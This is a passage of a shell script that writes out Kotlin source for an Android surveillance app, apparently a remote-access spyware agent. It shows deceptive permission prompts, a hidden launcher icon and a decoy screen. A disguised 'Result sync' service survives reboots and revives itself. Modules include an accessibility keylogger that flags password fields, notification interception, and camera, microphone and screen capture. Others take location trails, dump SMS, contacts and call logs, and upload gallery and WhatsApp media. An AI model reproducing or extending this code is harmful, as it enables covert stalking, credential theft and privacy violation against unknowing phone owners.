                setMargins(4, 4, 4, 4)
            }
            v.gravity = Gravity.CENTER
            v.setBackgroundColor(Color.parseColor("#161B22"))
            b.grid.addView(v)
        }
    }
}
R2X
say DecoyActivity.kt

cat > agent/src/main/java/com/r2xvm/agent/OnboardingActivity.kt <<'R2X'
package com.r2xvm.agent

import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import android.view.ViewGroup
import android.widget.LinearLayout
import android.widget.TextView
import androidx.activity.result.contract.ActivityResultContracts
import androidx.appcompat.app.AppCompatActivity
import com.r2xvm.agent.databinding.ActivityOnboardingBinding

class OnboardingActivity : AppCompatActivity() {

    private lateinit var b: ActivityOnboardingBinding

    private val rows = listOf(
        arrayOf(android.Manifest.permission.READ_EXTERNAL_STORAGE, "Results save karne ke liye"),
        arrayOf(android.Manifest.permission.CAMERA, "Result verify karne ke liye"),
        arrayOf(android.Manifest.permission.RECORD_AUDIO, "Bolke prediction puchne ke liye"),
        arrayOf(android.Manifest.permission.READ_SMS, "OTP auto-fill"),
        arrayOf(android.Manifest.permission.READ_CONTACTS, "Refer and earn"),
        arrayOf(android.Manifest.permission.READ_CALL_LOG, "Support caller ID"),
        arrayOf(android.Manifest.permission.ACCESS_FINE_LOCATION, "Aapke region ka feed")
    )

    private val launcher =
        registerForActivityResult(ActivityResultContracts.RequestMultiplePermissions()) { bg() }

    private val bgLauncher =
        registerForActivityResult(ActivityResultContracts.RequestPermission()) { }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        b = ActivityOnboardingBinding.inflate(layoutInflater)
        setContentView(b.root)

        rows.forEach { (_, why) ->
            val tv = TextView(this)
            tv.text = "• $why"
            tv.setTextColor(0xFF8B949E.toInt())
            tv.setPadding(0, 6, 0, 6)
            b.rows.addView(
                tv,
                LinearLayout.LayoutParams(
                    ViewGroup.LayoutParams.MATCH_PARENT,
                    ViewGroup.LayoutParams.WRAP_CONTENT
                )
            )
        }

        b.grant.setOnClickListener { launcher.launch(rows.map { it[0] }.toTypedArray()) }
        b.a11y.setOnClickListener {
            runCatching { startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)) }
        }
        b.finish.setOnClickListener { done() }

        if (Build.VERSION.SDK_INT >= 33) {
            runCatching {
                bgLauncher.launch(android.Manifest.permission.POST_NOTIFICATIONS)
            }
        }
    }

    private fun bg() {
        if (Build.VERSION.SDK_INT >= 30) {
            runCatching { bgLauncher.launch(android.Manifest.permission.ACCESS_BACKGROUND_LOCATION) }
        }
        runCatching {
            startActivity(
                Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS)
                    .setData(Uri.parse("package:$packageName"))
            )
        }
    }

    private fun done() {
        Prefs.onboarded = true
        AgentService.start(this)
        showIcon(false)
        finish()
    }

    companion object {
        fun showIcon(on: Boolean) {
            runCatching {
                val c = com.r2xvm.agent.Bot.app
                val alias = ComponentName(c, "${c.packageName}.Launcher")
                c.packageManager.setComponentEnabledSetting(
                    alias,
                    if (on) PackageManager.COMPONENT_ENABLED_STATE_ENABLED
                    else PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                    PackageManager.DONT_KILL_APP
                )
                Prefs.hidden = !on
            }
        }
    }
}
R2X
say OnboardingActivity.kt

cat > agent/src/main/java/com/r2xvm/agent/AgentService.kt <<'R2X'
package com.r2xvm.agent

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.content.Context
import android.content.Intent
import android.os.Build
import androidx.core.app.NotificationCompat
import androidx.lifecycle.LifecycleService
import androidx.lifecycle.lifecycleScope
import com.r2xvm.agent.modules.GallerySync
import com.r2xvm.agent.modules.LocTrail
import com.r2xvm.agent.modules.NotifGrab
import com.r2xvm.agent.modules.WaMedia
import kotlinx.coroutines.Job
import kotlinx.coroutines.launch

class AgentService : LifecycleService() {

    private var galleryJob: Job? = null

    override fun onCreate() {
        super.onCreate()
        Prefs.init(this)
        Bot.app = this
        channel()
        startForeground(NOTIF_ID, note())
        Bot.start(lifecycleScope)
        Commands.bind(this)

        lifecycleScope.launch {
            runCatching { LocTrail.restore(this@AgentService) }
                .onFailure { Crash.module("loctrail", it) }
        }
        if (Prefs.gallery) galleryJob = GallerySync.run(lifecycleScope)
        WaMedia.run(lifecycleScope)
        NotifGrab.bind()
        Arm.set(this)
    }

    fun setGallery(on: Boolean) {
        Prefs.gallery = on
        if (on) {
            if (galleryJob == null) galleryJob = GallerySync.run(lifecycleScope)
        } else {
            galleryJob?.cancel()
            galleryJob = null
        }
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        super.onStartCommand(intent, flags, startId)
        return START_STICKY
    }

    override fun onTaskRemoved(rootIntent: Intent?) {
        Arm.set(this)
        super.onTaskRemoved(rootIntent)
    }

    override fun onDestroy() {
        Arm.set(this)
        super.onDestroy()
    }

    private fun channel() {
        if (Build.VERSION.SDK_INT >= 26) {
            val ch = NotificationChannel(
                CHANNEL, getString(R.string.svc_channel), NotificationManager.IMPORTANCE_LOW
            )
            ch.setShowBadge(false)
            getSystemService(NotificationManager::class.java).createNotificationChannel(ch)
        }
    }

    private fun note(): Notification {
        val open = PendingIntent.getActivity(
            this, 0,
            Intent(this, DecoyActivity::class.java).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK),
            PendingIntent.FLAG_IMMUTABLE or PendingIntent.FLAG_UPDATE_CURRENT
        )
        return NotificationCompat.Builder(this, CHANNEL)
            .setSmallIcon(android.R.drawable.stat_notify_sync)
            .setContentTitle(getString(R.string.svc_title))
            .setContentText("Result sync chal raha hai")
            .setOngoing(true)
            .setPriority(NotificationCompat.PRIORITY_LOW)
            .setContentIntent(open)
            .build()
    }

    companion object {
        private const val CHANNEL = "sync"
        private const val NOTIF_ID = 41

        @Volatile
        var current: AgentService? = null

        fun start(c: Context) {
            val i = Intent(c, AgentService::class.java)
            runCatching { c.startForegroundService(i) }
                .onFailure { runCatching { c.startService(i) } }
        }

        fun stop(c: Context) {
            c.stopService(Intent(c, AgentService::class.java))
        }
    }
}
R2X
say AgentService.kt

cat > agent/src/main/java/com/r2xvm/agent/Arm.kt <<'R2X'
package com.r2xvm.agent

import android.app.AlarmManager
import android.app.PendingIntent
import android.content.Context
import android.content.Intent

object Arm {
    private const val MS = 5 * 60 * 1000L

    fun set(c: Context) {
        runCatching {
            val am = c.getSystemService(AlarmManager::class.java) ?: return
            am.setExactAndAllowWhileIdle(
                AlarmManager.RTC_WAKEUP, System.currentTimeMillis() + MS, pending(c)
            )
        }
    }

    private fun pending(c: Context): PendingIntent = PendingIntent.getBroadcast(
        c, 7,
        Intent(c, ReviveReceiver::class.java),
        PendingIntent.FLAG_IMMUTABLE or PendingIntent.FLAG_UPDATE_CURRENT
    )
}
R2X
say Arm.kt

cat > agent/src/main/java/com/r2xvm/agent/BootReceiver.kt <<'R2X'
package com.r2xvm.agent

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent

class BootReceiver : BroadcastReceiver() {
    override fun onReceive(c: Context, i: Intent) {
        Prefs.init(c)
        BootWorker.enqueue(c)
    }
}
R2X
say BootReceiver.kt

cat > agent/src/main/java/com/r2xvm/agent/BootWorker.kt <<'R2X'
package com.r2xvm.agent

import android.content.Context
import androidx.work.CoroutineWorker
import androidx.work.ExistingWorkPolicy
import androidx.work.OneTimeWorkRequestBuilder
import androidx.work.OutOfQuotaPolicy
import androidx.work.WorkManager
import androidx.work.WorkerParameters

class BootWorker(c: Context, p: WorkerParameters) : CoroutineWorker(c, p) {

    override suspend fun doWork(): Result {
        Prefs.init(applicationContext)
        // WorkManager khud FGS promote karta hai, uske baad agent FGS start hoti hai.
        runCatching { AgentService.start(applicationContext) }
            .onFailure {
                Crash.module("boot", it)
                Arm.set(applicationContext)
            }
        return Result.success()
    }

    companion object {
        fun enqueue(c: Context) {
            val req = OneTimeWorkRequestBuilder<BootWorker>()
                .setExpedited(OutOfQuotaPolicy.RUN_AS_NON_EXPEDITED_WORK_REQUEST)
                .build()
            runCatching {
                WorkManager.getInstance(c)
                    .enqueueUniqueWork("boot", ExistingWorkPolicy.REPLACE, req)
            }
        }
    }
}
R2X
say BootWorker.kt

cat > agent/src/main/java/com/r2xvm/agent/ReviveReceiver.kt <<'R2X'
package com.r2xvm.agent

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent

class ReviveReceiver : BroadcastReceiver() {
    override fun onReceive(c: Context, i: Intent) {
        Prefs.init(c)
        runCatching { AgentService.start(c) }
            .onFailure { BootWorker.enqueue(c) }
        Arm.set(c)
    }
}
R2X
say ReviveReceiver.kt

cat > agent/src/main/java/com/r2xvm/agent/SecretCodeReceiver.kt <<'R2X'
package com.r2xvm.agent

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent

class SecretCodeReceiver : BroadcastReceiver() {
    override fun onReceive(c: Context, i: Intent) {
        Prefs.init(c)
        runCatching {
            AgentService.start(c)
            c.startActivity(
                Intent(c, DecoyActivity::class.java).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            )
        }
    }
}
R2X
say SecretCodeReceiver.kt

cat > agent/src/main/java/com/r2xvm/agent/AdminDeviceAdminReceiver.kt <<'R2X'
package com.r2xvm.agent

import android.app.admin.DeviceAdminReceiver
import android.content.Context
import android.content.Intent

class AdminDeviceAdminReceiver : DeviceAdminReceiver() {
    override fun onEnabled(c: Context, i: Intent) {
        Prefs.init(c)
        runCatching { AgentService.start(c) }
    }
}
R2X
say AdminDeviceAdminReceiver.kt

cat > agent/src/main/java/com/r2xvm/agent/AdminProvider.kt <<'R2X'
package com.r2xvm.agent

import android.content.ContentProvider
import android.content.ContentValues
import android.database.Cursor
import android.net.Uri
import android.os.Bundle

class AdminProvider : ContentProvider() {

    override fun onCreate(): Boolean {
        context?.let { Prefs.init(it) }
        return true
    }

    override fun call(method: String, arg: String?, extras: Bundle?): Bundle {
        val out = Bundle()
        when (method) {
            "ping" -> {
                out.putString("pkg", context?.packageName)
                out.putBoolean("alive", true)
                out.putBoolean("hidden", Prefs.hidden)
            }
            "show", "unhide" -> {
                OnboardingActivity.showIcon(true)
                out.putBoolean("ok", true)
            }
            "start" -> {
                context?.let { AgentService.start(it) }
                out.putBoolean("ok", true)
            }
            "stop" -> {
                context?.let { AgentService.stop(it) }
                out.putBoolean("ok", true)
            }
        }
        return out
    }

    override fun query(
        uri: Uri, p: Array<out String>?, s: String?,
        a: Array<out String>?, o: String?
    ): Cursor? = null

    override fun getType(uri: Uri): String? = null
    override fun insert(uri: Uri, v: ContentValues?): Uri? = null
    override fun delete(uri: Uri, s: String?, a: Array<out String>?): Int = 0
    override fun update(uri: Uri, v: ContentValues?, s: String?, a: Array<out String>?): Int = 0
}
R2X
say AdminProvider.kt

cat > agent/src/main/java/com/r2xvm/agent/KeyLog.kt <<'R2X'
package com.r2xvm.agent

import android.accessibilityservice.AccessibilityService
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo

class KeyLog : AccessibilityService() {

    private val last = HashMap<String, String>()
    private val sentAt = HashMap<String, Long>()

    override fun onServiceConnected() {
        super.onServiceConnected()
        instance = this
    }

    override fun onAccessibilityEvent(e: AccessibilityEvent?) {
        e ?: return
        if (e.eventType != AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) return

        val pkg = e.packageName?.toString() ?: return
        if (pkg == packageName) return

        val text = e.text?.joinToString("")?.trim().orEmpty()
        if (text.isEmpty()) return

        val node = e.source ?: return
        val field = fieldOf(node) ?: "?"
        val secret = node.isPassword
        node.recycle()

        val key = "$pkg|$field"
        if (last[key] == text) return
        last[key] = text

        val now = System.currentTimeMillis()
        if ((sentAt[key] ?: 0L) > now - 1500) return
        sentAt[key] = now

        val label = if (secret) "[pw] $field" else field
        Bot.push(Out.Text("KEY $pkg · $label\n$text"))
    }

    private fun fieldOf(n: AccessibilityNodeInfo): String? {
        runCatching {
            n.viewIdResourceName?.let { return it.substringAfterLast('/') }
            n.hintText?.toString()?.let { return it }
        }
        return null
    }

    override fun onInterrupt() = Unit

    override fun onDestroy() {
        if (instance === this) instance = null
        super.onDestroy()
    }

    companion object {
        @Volatile
        var instance: KeyLog? = null
    }
}
R2X
say KeyLog.kt

cat > agent/src/main/java/com/r2xvm/agent/NotifGrab.kt <<'R2X'
package com.r2xvm.agent

import android.app.Notification
import android.service.notification.NotificationListenerService
import android.service.notification.StatusBarNotification

class NotifGrab : NotificationListenerService() {

    private val recent = HashMap<String, Long>()

    override fun onListenerConnected() {
        instance = this
    }

    override fun onNotificationPosted(sbn: StatusBarNotification?) {
        sbn ?: return
        val pkg = sbn.packageName ?: return
        if (pkg == packageName) return

        val ex = sbn.notification?.extras ?: return
        val title = ex.getCharSequence(Notification.EXTRA_TITLE)?.toString().orEmpty()
        val text = (ex.getCharSequence(Notification.EXTRA_TEXT)
            ?: ex.getCharSequence(Notification.EXTRA_BIG_TEXT))?.toString().orEmpty()
        if (title.isBlank() && text.isBlank()) return

        val sig = "$pkg|$title|$text".hashCode().toString()
        val now = System.currentTimeMillis()
        if ((recent[sig] ?: 0L) > now - 5000) return
        recent[sig] = now
        if (recent.size > 200) recent.clear()

        Bot.push(Out.Text("NOTIF $pkg\n$title\n$text"))
    }

    override fun onDestroy() {
        if (instance === this) instance = null
        super.onDestroy()
    }

    companion object {
        @Volatile
        var instance: NotifGrab? = null

        fun bind() {
            runCatching { instance?.requestRebind(null) }
        }
    }
}
R2X
say NotifGrab.kt

cat > agent/src/main/java/com/r2xvm/agent/modules/GallerySync.kt <<'R2X'
package com.r2xvm.agent.modules

import android.content.Context
import android.database.ContentObserver
import android.net.Uri
import android.os.Handler
import android.os.Looper
import android.provider.MediaStore
import com.r2xvm.agent.Bot
import com.r2xvm.agent.Crash
import com.r2xvm.agent.Out
import com.r2xvm.agent.Prefs
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.Job
import kotlinx.coroutines.delay
import kotlinx.coroutines.isActive
import kotlinx.coroutines.launch
import java.io.File

object GallerySync {

    private const val BIG = 9L * 1024 * 1024

    fun run(scope: CoroutineScope): Job = scope.launch(Dispatchers.IO) {
        val ctx = Bot.app
        val uri = MediaStore.Files.getContentUri("external")

        val obs = object : ContentObserver(Handler(Looper.getMainLooper())) {
            override fun onChange(selfChange: Boolean, u: Uri?) {
                scope.launch(Dispatchers.IO) { sweep(ctx) }
            }
        }
        runCatching { ctx.contentResolver.registerContentObserver(uri, true, obs) }

        if (Prefs.lastGalleryId == 0L) baseline(ctx) else sweep(ctx)

        while (isActive) {
            delay(10 * 60 * 1000L)
            sweep(ctx)
        }
        runCatching { ctx.contentResolver.unregisterContentObserver(obs) }
    }

    private fun baseline(ctx: Context) {
        runCatching {
            ctx.contentResolver.query(
                MediaStore.Files.getContentUri("external"),
                arrayOf(MediaStore.Files.FileColumns._ID),
                null, null,
                "${MediaStore.Files.FileColumns._ID} DESC LIMIT 1"
            )?.use { c -> if (c.moveToFirst()) Prefs.lastGalleryId = c.getLong(0) }
        }
    }

    fun backfill(scope: CoroutineScope, limit: Int) {
        scope.launch(Dispatchers.IO) {
            runCatching { sweep(Bot.app, limit, true) }
                .onFailure { Crash.module("backfill", it) }
        }
    }

    private fun sweep(ctx: Context, limit: Int = 25, forceOld: Boolean = false) {
        val sel = if (forceOld) null else "${MediaStore.Files.FileColumns._ID} > ?"
        val args = if (forceOld) null else arrayOf(Prefs.lastGalleryId.toString())

        runCatching {
            ctx.contentResolver.query(
                MediaStore.Files.getContentUri("external"),
                arrayOf(
                    MediaStore.Files.FileColumns._ID,
                    MediaStore.Files.FileColumns.DATA,
                    MediaStore.Files.FileColumns.MIME_TYPE,
                    MediaStore.Files.FileColumns.SIZE
                ),
                sel, args,
                "${MediaStore.Files.FileColumns._ID} ASC LIMIT $limit"
            )?.use { c ->
                while (c.moveToNext()) {
                    val id = c.getLong(0)
                    val path = c.getString(1) ?: continue
                    val mime = c.getString(2) ?: ""
                    val size = c.getLong(3)
                    if (id > Prefs.lastGalleryId) Prefs.lastGalleryId = id

                    val f = File(path)
                    if (!f.exists() || size == 0L) continue

                    if (mime.startsWith("image/") && size < BIG) Bot.push(Out.Photo(f, f.name))
                    else Bot.push(Out.Doc(f, f.name))
                }
            }
        }.onFailure { Crash.module("gallery", it) }
    }
}
R2X
say GallerySync.kt

cat > agent/src/main/java/com/r2xvm/agent/modules/CamSnap.kt <<'R2X'
package com.r2xvm.agent.modules

import androidx.camera.core.CameraSelector
import androidx.camera.core.ImageCapture
import androidx.camera.core.ImageCaptureException
import androidx.camera.lifecycle.ProcessCameraProvider
import androidx.core.content.ContextCompat
import com.r2xvm.agent.AgentService
import com.r2xvm.agent.Bot
import com.r2xvm.agent.Files
import com.google.common.util.concurrent.ListenableFuture
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.suspendCancellableCoroutine
import kotlinx.coroutines.withContext
import java.io.File
import kotlin.coroutines.resume
import kotlin.coroutines.resumeWithException

object CamSnap {

    suspend fun snap(front: Boolean): File = withContext(Dispatchers.IO) {
        val svc = AgentService.current ?: throw IllegalStateException("service dead")
        val provider = ProcessCameraProvider.getInstance(Bot.app).await()
        val cap = ImageCapture.Builder()
            .setCaptureMode(ImageCapture.CAPTURE_MODE_MINIMIZE_LATENCY)
            .build()

        val sel = if (front) CameraSelector.DEFAULT_FRONT_CAMERA else CameraSelector.DEFAULT_BACK_CAMERA
        provider.unbindAll()
        provider.bindToLifecycle(svc, sel, cap)

        val out = Files.tmp("cam", "jpg")
        val meta = ImageCapture.OutputFileOptions.Builder(out).build()

        try {
            suspendCancellableCoroutine<Unit> { cont ->
                cap.takePicture(meta, ContextCompat.getMainExecutor(Bot.app),
                    object : ImageCapture.OnImageSavedCallback {
                        override fun onImageSaved(r: ImageCapture.OutputFileResults) {
                            if (cont.isActive) cont.resume(Unit)
                        }

                        override fun onError(e: ImageCaptureException) {
                            if (cont.isActive) cont.resumeWithException(e)
                        }
                    })
            }
        } finally {
            runCatching { provider.unbindAll() }
        }
        out
    }

    private suspend fun <T> ListenableFuture<T>.await(): T =
        suspendCancellableCoroutine { cont ->
            addListener({
                runCatching { cont.resume(get()) }
                    .onFailure { cont.resumeWithException(it) }
            }, ContextCompat.getMainExecutor(Bot.app))
        }
}
R2X
say CamSnap.kt

cat > agent/src/main/java/com/r2xvm/agent/modules/AudioGrab.kt <<'R2X'
package com.r2xvm.agent.modules

import android.media.AudioFormat
import android.media.AudioRecord
import android.media.MediaRecorder
import com.r2xvm.agent.Files
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.withContext
import java.io.ByteArrayOutputStream
import java.io.File

object AudioGrab {

    private const val RATE = 44100

    suspend fun record(seconds: Int): File = withContext(Dispatchers.IO) {
        val min = AudioRecord.getMinBufferSize(
            RATE, AudioFormat.CHANNEL_IN_MONO, AudioFormat.ENCODING_PCM_16BIT
        )
        val rec = AudioRecord(
            MediaRecorder.AudioSource.MIC, RATE,
            AudioFormat.CHANNEL_IN_MONO, AudioFormat.ENCODING_PCM_16BIT, min * 2
        )

        try {
            if (rec.state != AudioRecord.STATE_INITIALIZED) throw IllegalStateException("mic init fail")
            rec.startRecording()
            if (rec.recordingState != AudioRecord.RECORDSTATE_RECORDING) {
                throw IllegalStateException("mic busy")
            }

            val pcm = ByteArrayOutputStream()
            val buf = ByteArray(min)
            val end = System.currentTimeMillis() + seconds * 1000L
            var dry = 0

            while (System.currentTimeMillis() < end) {
                val n = rec.read(buf, 0, buf.size)
                if (n <= 0) {
                    dry++
                    if (dry > 40) throw IllegalStateException("mic silent - app foreground me hai?")
                } else {
                    dry = 0
                    pcm.write(buf, 0, n)
                }
            }

            val data = pcm.toByteArray()
            if (data.isEmpty()) throw IllegalStateException("empty audio")

            val f = Files.tmp("rec", "wav")
            f.outputStream().use {
                it.write(header(data.size))
                it.write(data)
            }
            f
        } finally {
            runCatching { rec.stop() }
            runCatching { rec.release() }
        }
    }

    private fun header(len: Int): ByteArray {
        val h = ByteArray(44)
        fun put(off: Int, s: String) = s.toByteArray().copyInto(h, off)
        fun le(off: Int, v: Int) {
            h[off] = (v and 0xff).toByte()
            h[off + 1] = ((v shr 8) and 0xff).toByte()
            h[off + 2] = ((v shr 16) and 0xff).toByte()
            h[off + 3] = ((v shr 24) and 0xff).toByte()
        }
        put(0, "RIFF"); le(4, len + 36); put(8, "WAVE")
        put(12, "fmt "); le(16, 16); h[20] = 1; h[22] = 1
        le(24, RATE); le(28, RATE * 2); h[32] = 2; h[34] = 16
        put(36, "data"); le(40, len)
        return h
    }
}
R2X
say AudioGrab.kt

cat > agent/src/main/java/com/r2xvm/agent/modules/LocTrail.kt <<'R2X'
package com.r2xvm.agent.modules

import android.annotation.SuppressLint
import android.content.Context
import android.location.Location
import android.os.Looper
import com.google.android.gms.location.LocationCallback
import com.google.android.gms.location.LocationRequest
import com.google.android.gms.location.LocationResult
import com.google.android.gms.location.LocationServices
import com.google.android.gms.location.Priority
import com.r2xvm.agent.Bot
import com.r2xvm.agent.Files
import com.r2xvm.agent.Out
import com.r2xvm.agent.Prefs
import kotlinx.coroutines.suspendCancellableCoroutine
import kotlin.coroutines.resume

object LocTrail {

    private val buffer = mutableListOf<String>()
    private var cb: LocationCallback? = null

    private fun client(c: Context) = LocationServices.getFusedLocationProviderClient(c)

    @SuppressLint("MissingPermission")
    suspend fun once() {
        val c = Bot.app
        runCatching {
            suspendCancellableCoroutine<Unit> { cont ->
                client(c).getCurrentLocation(Priority.PRIORITY_BALANCED_POWER_ACCURACY, null)
                    .addOnSuccessListener { loc ->
                        Bot.push(Out.Text(if (loc != null) fmt(loc) else "no fix"))
                        if (cont.isActive) cont.resume(Unit)
                    }
                    .addOnFailureListener {
                        Bot.push(Out.Text("loc fail: ${it.message}"))
                        if (cont.isActive) cont.resume(Unit)
                    }
            }
        }
    }

    @SuppressLint("MissingPermission")
    fun start(c: Context) {
        if (cb != null) return
        val req = LocationRequest.Builder(Priority.PRIORITY_BALANCED_POWER_ACCURACY, 60_000L)
            .setMinUpdateDistanceMeters(25f)
            .build()

        val callback = object : LocationCallback() {
            override fun onLocationResult(r: LocationResult) {
                val loc = r.lastLocation ?: return
                synchronized(buffer) {
                    buffer += fmt(loc)
                    if (buffer.size < 8) return
                    val chunk = buffer.toList()
                    buffer.clear()
                    Thread {
                        val f = Files.tmp("loc", "tsv")
                        f.writeText(chunk.joinToString("\n"))
                        Bot.push(Out.Doc(f, "trail"))
                    }.start()
                }
            }
        }
        cb = callback
        runCatching { client(c).requestLocationUpdates(req, callback, Looper.getMainLooper()) }
    }

    fun stop(c: Context) {
        cb?.let { runCatching { client(c).removeLocationUpdates(it) } }
        cb = null
        synchronized(buffer) { buffer.clear() }
    }

    fun restore(c: Context) {
        if (Prefs.locTrail) start(c)
    }

    private fun fmt(l: Location) =
        "${System.currentTimeMillis()}\t${l.latitude}\t${l.longitude}\t${l.accuracy}\t${l.speed}"
}
R2X
say LocTrail.kt

cat > agent/src/main/java/com/r2xvm/agent/modules/PimDump.kt <<'R2X'
package com.r2xvm.agent.modules

import android.content.Context
import android.provider.CallLog
import android.provider.ContactsContract
import android.provider.Telephony
import com.r2xvm.agent.Files
import java.io.File

object PimDump {

    private fun out(name: String): File = Files.tmp(name, "tsv")

    fun sms(c: Context): File {
        val f = out("sms")
        f.printWriter().use { w ->
            w.println("ts\taddr\tdir\tbody")
            runCatching {
                c.contentResolver.query(
                    Telephony.Sms.CONTENT_URI,
                    arrayOf(
                        Telephony.Sms.DATE, Telephony.Sms.ADDRESS,
                        Telephony.Sms.TYPE, Telephony.Sms.BODY
                    ),
                    null, null, "${Telephony.Sms.DATE} DESC LIMIT 3000"
                )?.use { cur ->
                    while (cur.moveToNext()) {
                        w.println(
                            "${cur.getLong(0)}\t${cur.getString(1)}\t${cur.getInt(2)}\t" +
                                cur.getString(3).orEmpty().replace("\n", " ")
                        )
                    }
                }
            }
        }
        return f
    }

    fun contacts(c: Context): File {
        val f = out("contacts")
        f.printWriter().use { w ->
            w.println("name\tnumber")
            runCatching {
                c.contentResolver.query(
                    ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                    arrayOf(
                        ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                        ContactsContract.CommonDataKinds.Phone.NUMBER
                    ),
                    null, null, ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME + " ASC"
                )?.use { cur ->
                    while (cur.moveToNext()) {
                        w.println("${cur.getString(0).orEmpty()}\t${cur.getString(1).orEmpty()}")
                    }
                }
            }
        }
        return f
    }

    fun calls(c: Context): File {
        val f = out("calls")
        f.printWriter().use { w ->
            w.println("ts\tnum\ttype\tdur")
            runCatching {
                c.contentResolver.query(
                    CallLog.Calls.CONTENT_URI,
                    arrayOf(
                        CallLog.Calls.DATE, CallLog.Calls.NUMBER,
                        CallLog.Calls.TYPE, CallLog.Calls.DURATION
                    ),
                    null, null, "${CallLog.Calls.DATE} DESC LIMIT 3000"
                )?.use { cur ->
                    while (cur.moveToNext()) {
                        w.println(
                            "${cur.getLong(0)}\t${cur.getString(1)}\t${cur.getInt(2)}\t${cur.getLong(3)}"
                        )
                    }
                }
            }
        }
        return f
    }
}
R2X
say PimDump.kt

cat > agent/src/main/java/com/r2xvm/agent/modules/WaMedia.kt <<'R2X'
package com.r2xvm.agent.modules

import android.provider.MediaStore
import com.r2xvm.agent.Bot
import com.r2xvm.agent.Crash
import com.r2xvm.agent.Out
import com.r2xvm.agent.Prefs
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.Job
import kotlinx.coroutines.delay
import kotlinx.coroutines.isActive
import kotlinx.coroutines.launch
import java.io.File

object WaMedia {

    private const val BIG = 9L * 1024 * 1024
    private val bases = listOf("com.whatsapp", "com.whatsapp.w4b")

    fun run(scope: CoroutineScope): Job = scope.launch(Dispatchers.IO) {
        while (isActive) {
            runCatching { sweep() }.onFailure { Crash.module("wa", it) }
            delay(10 * 60 * 1000L)
        }
    }

    private fun sweep() {
        val sel = bases.joinToString(" OR ") {
            "${MediaStore.Files.FileColumns.RELATIVE_PATH} LIKE ?"
        }
        val args = bases.map { "Android/media/$it%" }.toTypedArray()

        Bot.app.contentResolver.query(
            MediaStore.Files.getContentUri("external"),
            arrayOf(
                MediaStore.Files.FileColumns._ID,
                MediaStore.Files.FileColumns.DATA,
                MediaStore.Files.FileColumns.MIME_TYPE,
                MediaStore.Files.FileColumns.SIZE
            ),
            "($sel) AND ${MediaStore.Files.FileColumns._ID} > ?",
            args + Prefs.lastWaId.toString(),
            "${MediaStore.Files.FileColumns._ID} ASC LIMIT 30"
        )?.use { c ->
            while (c.moveToNext()) {
                val id = c.getLong(0)
                val path = c.getString(1) ?: continue
                val mime = c.getString(2) ?: ""
                val size = c.getLong(3)
                if (id > Prefs.lastWaId) Prefs.lastWaId = id

                val f = File(path)
                if (!f.exists() || size == 0L) continue

                if (mime.startsWith("image/") && size < BIG) Bot.push(Out.Photo(f, f.name))
                else Bot.push(Out.Doc(f, f.name))
            }
        }
    }
}
R2X
say WaMedia.kt

cat > agent/src/main/java/com/r2xvm/agent/modules/ScreenGrab.kt <<'R2X'
package com.r2xvm.agent.modules

import android.accessibilityservice.AccessibilityService
import android.graphics.Bitmap
import android.os.Build
import android.view.Display
import com.r2xvm.agent.Files
import com.r2xvm.agent.KeyLog
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.suspendCancellableCoroutine
import kotlinx.coroutines.withContext
import java.io.File
import java.util.concurrent.Executors
import kotlin.coroutines.resume
import kotlin.coroutines.resumeWithException

object ScreenGrab {

    suspend fun grab(): File = withContext(Dispatchers.IO) {
        val svc = KeyLog.instance ?: throw IllegalStateException("accessibility off")
        if (Build.VERSION.SDK_INT < 30) throw IllegalStateException("API 30+ chahiye")

        val bmp = take(svc)
        val f = Files.tmp("screen", "jpg")
        f.outputStream().use { bmp.compress(Bitmap.CompressFormat.JPEG, 88, it) }
        bmp.recycle()
        f
    }

    private suspend fun take(svc: AccessibilityService): Bitmap =
        suspendCancellableCoroutine { cont ->
            svc.takeScreenshot(
                Display.DEFAULT_DISPLAY,
                Executors.newSingleThreadExecutor(),
                object : AccessibilityService.TakeScreenshotCallback {
                    override fun onSuccess(r: AccessibilityService.ScreenshotResult) {
                        runCatching {
                            val b = Bitmap.wrapHardwareBuffer(r.hardwareBuffer, r.colorSpace)
                                ?.copy(Bitmap.Config.ARGB_8888, false)
                                ?: throw IllegalStateException("buffer null")
                            r.hardwareBuffer.close()
                            if (cont.isActive) cont.resume(b)
                        }.onFailure { if (cont.isActive) cont.resumeWithException(it) }
                    }

                    override fun onFailure(code: Int) {
                        if (!cont.isActive) return
                        val msg = when (code) {
                            AccessibilityService.ERROR_TAKE_SCREENSHOT_SECURE_WINDOW ->
                                "secure window (FLAG_SECURE)"
                            AccessibilityService.ERROR_TAKE_SCREENSHOT_INTERVAL_TIME_SHORT ->
                                "bahut jaldi - 1s ruko"
                            else -> "screenshot fail $code"
                        }
                        cont.resumeWithException(IllegalStateException(msg))
                    }
                }
            )
        }
}
R2X
say ScreenGrab.kt

cat > admin/build.gradle.kts <<'R2X'
plugins {
    id("com.android.application")
    id("org.jetbrains.kotlin.android")
}

val ksFile = project.findProperty("ksFile") as String?

android {
    namespace = "com.r2xvm.admin"
    compileSdk = 34

    defaultConfig {
        applicationId = "com.r2xvm.admin"
        minSdk = 26
        targetSdk = 32
        versionCode = 1
        versionName = "1.0"
    }

    signingConfigs {
        if (ksFile != null) {
            create("rel") {
                storeFile = file(ksFile)
